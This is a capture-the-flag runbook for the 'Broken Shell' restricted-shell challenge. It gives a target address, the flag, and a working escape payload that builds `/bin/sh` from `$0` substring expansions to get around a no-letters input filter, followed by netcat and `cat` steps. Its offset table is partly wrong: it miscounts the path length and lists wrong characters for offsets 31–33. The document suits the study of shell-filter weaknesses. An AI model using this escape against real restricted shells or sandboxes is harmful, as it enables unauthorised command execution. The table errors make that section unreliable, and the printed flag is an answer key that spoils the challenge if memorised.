# Broken Shell :  RUNBOOK.md
## Operational Guide

### Challenge Overview
- **Challenge:** Broken Shell (Easy, 4.8★, 46 solves, 260 XP)
- **Category:** Restricted Shell / Sandbox Escape
- **Target:** `154.57.164.75:32324`
- **Flag:** `HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}`

### Sandbox Behavior
The remote service presents a restricted shell (prompt `Broken@Shell$ `) that accepts only the following character class:

```
^[0-9${}/?"[:space:]:&>_=()]+$
```

**No alphabetic characters (A-Z, a-z) are permitted in the input.** Any input containing letters is rejected with `[-] Error: Command contains disallowed characters.` and the prompt reappears.

The shell itself is `/home/restricted_user/broken_shell.sh` (accessible as `$0`). The script enforces the filter before executing each command.

### Key Insight
The filter inspects the **raw input string**, not the result of expansion. Therefore any bash parameter expansion whose *syntax* contains only allowed characters is valid, even if it expands to text containing letters.

The primitive is **substring expansion**: `${0:OFFSET:LENGTH}` extracts a slice of `$0`. Since `$0` = `/home/restricted_user/broken_shell.sh`, this yields every character of the script path :  including letters :  while the input remains letter-free.

### Attack Strategy
1. **Decode `$0`** by probing `${0:N:1}` for N = 0..14 (confirmed) and beyond to recover the full path.
2. **Build `/bin/sh`** from characters extracted at known offsets in `$0`.
3. **Spawn unrestricted shell** :  `/bin/sh` bypasses the filter entirely (it does not re-run the script).
4. **Read the flag** at `/home/restricted_user/this_is_the_flag_gg`.

### File Locations
- Target: `154.57.164.75:32324` (TCP)
- Flag file: `/home/restricted_user/this_is_the_flag_gg` (163 bytes, readable by all)
- Script: `/home/restricted_user/broken_shell.sh` (2813 bytes, owned by root)

### Step-by-Step Execution

**Step 1 :  Connect and probe `$0`**
```bash
nc 154.57.164.75 32324
```
Send (one per line, each is a separate command):
```
${0:0:1}
${0:1:1}
${0:2:1}
...
```
Observe the `command not found` / `Is a directory` errors to read each character. Alternatively, build `/bin/sh` directly using known offsets.

**Step 2 :  Spawn `/bin/sh`**
Send this single line (input contains only digits, `:`, `{`, `}` :  all allowed):
```
${0:0:1}${0:22:1}${0:11:1}${0:27:1}${0:0:1}${0:29:1}${0:30:1}
```
This expands to `/bin/sh` and spawns a regular shell (prompt `$`).

**Step 3 :  Read the flag**
```
cat /home/restricted_user/this_is_the_flag_gg
```

**Step 4 :  Verify the flag**
The flag is `HTB{?y0u?4r3?4?tru3?b45h?3xp3rt}`.

### Character Offsets in `$0`
`$0` = `/home/restricted_user/broken_shell.sh` (34 chars)

| Offset | Char | Context |
|--------|------|--------|
| 0 | `/` | path root |
| 1 | `h` | home |
| 2 | `o` | home |
| 3 | `m` | home |
| 4 | `e` | home |
| 5 | `/` | separator |
| 6 | `r` | restricted |
| 7 | `e` | restricted |
| 8 | `s` | restricted |
| 9 | `t` | restricted |
| 10 | `r` | restricted |
| 11 | `i` | restricted |
| 12 | `c` | restricted |
| 13 | `t` | restricted |
| 14 | `e` | restricted |
| 15 | `d` | restricted |
| 16 | `_` | restricted_user |
| 17 | `u` | user |
| 18 | `s` | user |
| 19 | `e` | user |
| 20 | `r` | user |
| 21 | `/` | separator |
| 22 | `b` | broken_shell.sh |
| 23 | `r` | broken |
| 24 | `o` | broken |
| 25 | `k` | broken |
| 26 | `e` | broken |
| 27 | `n` | broken |
| 28 | `_` | broken_shell |
| 29 | `s` | shell |
| 30 | `h` | shell |
| 31 | `.` | extension |
| 32 | `s` | sh |
| 33 | `h` | sh |

**`/bin/sh` construction:**
- `/` → offset 0
- `b` → offset 22
- `i` → offset 11
- `n` → offset 27
- `/` → offset 0
- `s` → offset 29
- `h` → offset 30

### Dependencies
- `nc` (netcat) or any TCP client
- Bash on the remote host (the restricted script uses bash parameter expansion)

### Troubleshooting
- **`[-] Error: Command contains disallowed characters.`** :  You included a letter in the input. Remove all A-Z/a-z and retry using only expansions.
- **`/bin/sh: 0: can't access tty; job control turned off`** :  Normal for non-interactive `/dev/tcp`/pipe usage; the shell still executes commands.
- **Connection drops** :  Reconnect and resend the `/bin/sh` line; the restricted script restarts each connection.

### Notes
- The flag file has a hint line on line 1 and the flag on line 2 :  always `cat` the full file rather than reading only the first line.
- The restricted script is owned by root and is not writable by `restricted_user`; the escape relies on spawning a new shell, not modifying the script.